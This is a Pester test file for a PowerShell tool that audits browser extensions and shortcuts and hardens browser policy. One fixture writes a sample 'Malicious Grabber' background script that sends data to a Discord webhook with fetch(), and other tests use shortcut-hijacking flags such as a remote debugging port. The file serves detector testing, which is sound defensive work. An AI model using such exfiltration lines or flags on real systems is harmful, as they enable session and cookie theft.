#===========================================================================
# Tests - Invoke-KaanBrowserSessionShield & Undo-KaanBrowserSessionShield
#===========================================================================

BeforeAll {
    $script:repoRoot = (Resolve-Path (Join-Path $PSScriptRoot "..")).Path
    . (Join-Path $script:repoRoot "functions\public\Invoke-KaanBrowserSessionShield.ps1")
    . (Join-Path $script:repoRoot "functions\public\Undo-KaanBrowserSessionShield.ps1")
    function Write-KaanUiLog { param($Level, $Component, $Message) }
    function Set-KaanPolicyBundle { param($BundleName, $Values, $Component, [switch]$DryRun) $true }
    function Restore-KaanPolicyBundle { param($BundleName, $Defaults, $Component, [switch]$DryRun) $true }
}

Describe "Invoke-KaanBrowserSessionShield extension analysis" {
    It "scans and detects dangerous permissions in manifest" {
        $tempExt = Join-Path $TestDrive "ChromeUserData\Default\Extensions\testext\1.0.0"
        $null = New-Item -ItemType Directory -Path $tempExt -Force
        $manifestJson = @{
            name = "Suspicious Extension"
            version = "1.0.0"
            permissions = @("webRequestBlocking", "cookies", "storage")
        } | ConvertTo-Json
        Set-Content -LiteralPath (Join-Path $tempExt "manifest.json") -Value $manifestJson -Encoding UTF8

        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like "*Chrome*" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "manifest.json") } )
        } -ParameterFilter { $Path -like "*Chrome*manifest.json" }

        $results = @(Invoke-KaanBrowserSessionShield -AuditShortcuts:$false)
        $suspicious = $results | Where-Object { $_.ExtensionName -eq "Suspicious Extension" }
        $suspicious | Should -Not -BeNullOrEmpty
        $suspicious.RiskLevel | Should -Be "Yuksek Risk"
        $suspicious.HighRiskPermissions | Should -Match "webRequestBlocking"
    }

    It "detects C2 webhooks in deep script scan" {
        $tempExt = Join-Path $TestDrive "EdgeUserData\Default\Extensions\c2ext\1.0.0"
        $null = New-Item -ItemType Directory -Path $tempExt -Force
        $manifestJson = @{
            name = "Malicious Grabber"
            version = "1.0.0"
            permissions = @("cookies")
        } | ConvertTo-Json
        Set-Content -LiteralPath (Join-Path $tempExt "manifest.json") -Value $manifestJson -Encoding UTF8
        Set-Content -LiteralPath (Join-Path $tempExt "background.js") -Value "fetch('https://discord.com/api/webhooks/123/abc', {method:'POST'});" -Encoding UTF8

        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like "*Edge*" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "manifest.json") } )
        } -ParameterFilter { $Path -like "*Edge*manifest.json" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "background.js"); Name = "background.js" } )
        } -ParameterFilter { $Filter -eq "*.js" }

        $results = @(Invoke-KaanBrowserSessionShield -DeepScriptScan -AuditShortcuts:$false)
        $grabber = $results | Where-Object { $_.ExtensionName -eq "Malicious Grabber" }
        $grabber | Should -Not -BeNullOrEmpty
        $grabber.RiskLevel | Should -Be "Kritik Tehdit"
        $grabber.SuspiciousFindings | Should -Match "Webhook"
    }
}

Describe "Invoke-KaanBrowserSessionShield hardening and undo" {
    It "triggers Set-KaanPolicyBundle on -Harden" {
        Mock Set-KaanPolicyBundle { $true }
        Invoke-KaanBrowserSessionShield -Harden -AuditShortcuts:$false | Out-Null
        Should -Invoke -CommandName Set-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }

    It "delegates undo to Undo-KaanBrowserSessionShield on -Undo" {
        Mock Restore-KaanPolicyBundle { $true }
        Invoke-KaanBrowserSessionShield -Undo | Should -BeTrue
        Should -Invoke -CommandName Restore-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }

    It "Undo-KaanBrowserSessionShield restores policy bundle" {
        Mock Restore-KaanPolicyBundle { $true }
        Undo-KaanBrowserSessionShield | Should -BeTrue
        Should -Invoke -CommandName Restore-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }
}
# A fake WScript.Shell hands out one Chrome shortcut; browser profiles are reported missing, so the
# extension scan reads nothing on the machine running the tests.
Describe "Invoke-KaanBrowserSessionShield shortcut audit" {
    BeforeEach {
        $script:shortcut = [pscustomobject]@{ TargetPath = 'C:\Program Files\Google\Chrome\Application\chrome.exe'; Arguments = ''; Saved = 0 }
        $script:shortcut | Add-Member -MemberType ScriptMethod -Name Save -Value { $this.Saved++ }
        $shell = [pscustomobject]@{}
        $shell | Add-Member -MemberType ScriptMethod -Name CreateShortcut -Value { param($Path) $script:shortcut }
        Mock New-Object { $shell } -ParameterFilter { $ComObject -eq 'WScript.Shell' }
        Mock Test-Path { $false } -ParameterFilter { $LiteralPath -like '*User Data*' }
        Mock Get-ChildItem { [pscustomobject]@{ FullName = 'C:\Users\u\Desktop\Chrome.lnk'; Name = 'Chrome.lnk' } } -ParameterFilter { $Filter -eq '*.lnk' }
        Mock Set-KaanPolicyBundle { $true }
        Mock Write-KaanUiLog { }
        $global:sync = [hashtable]::Synchronized(@{ DryRun = $false })
    }

    AfterEach { Remove-Variable -Name sync -Scope Global -ErrorAction SilentlyContinue }

    It "flags '<Arguments>' under tr-TR as well" -TestCases @(
        @{ Arguments = '--REMOTE-DEBUGGING-PORT=9222' }
        @{ Arguments = '--DISABLE-WEB-SECURITY' }
        @{ Arguments = '--Load-Extension=C:\x' }
    ) {
        $script:shortcut.Arguments = $Arguments
        $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
        try {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo('tr-TR')
            $findings = @(Invoke-KaanBrowserSessionShield | Where-Object { $_.HighRiskPermissions -eq 'Shortcut Hijacking' })
        } finally {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture
        }

        $findings.Count | Should -BeGreaterThan 0
    }

    It "strips an upper-case debugging port when hardening under tr-TR" {
        $script:shortcut.Arguments = '--REMOTE-DEBUGGING-PORT=9222 --profile-directory=Default'
        $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
        try {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo('tr-TR')
            Invoke-KaanBrowserSessionShield -Harden | Out-Null
        } finally {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture
        }

        $script:shortcut.Arguments | Should -Be '--profile-directory=Default'
    }
}
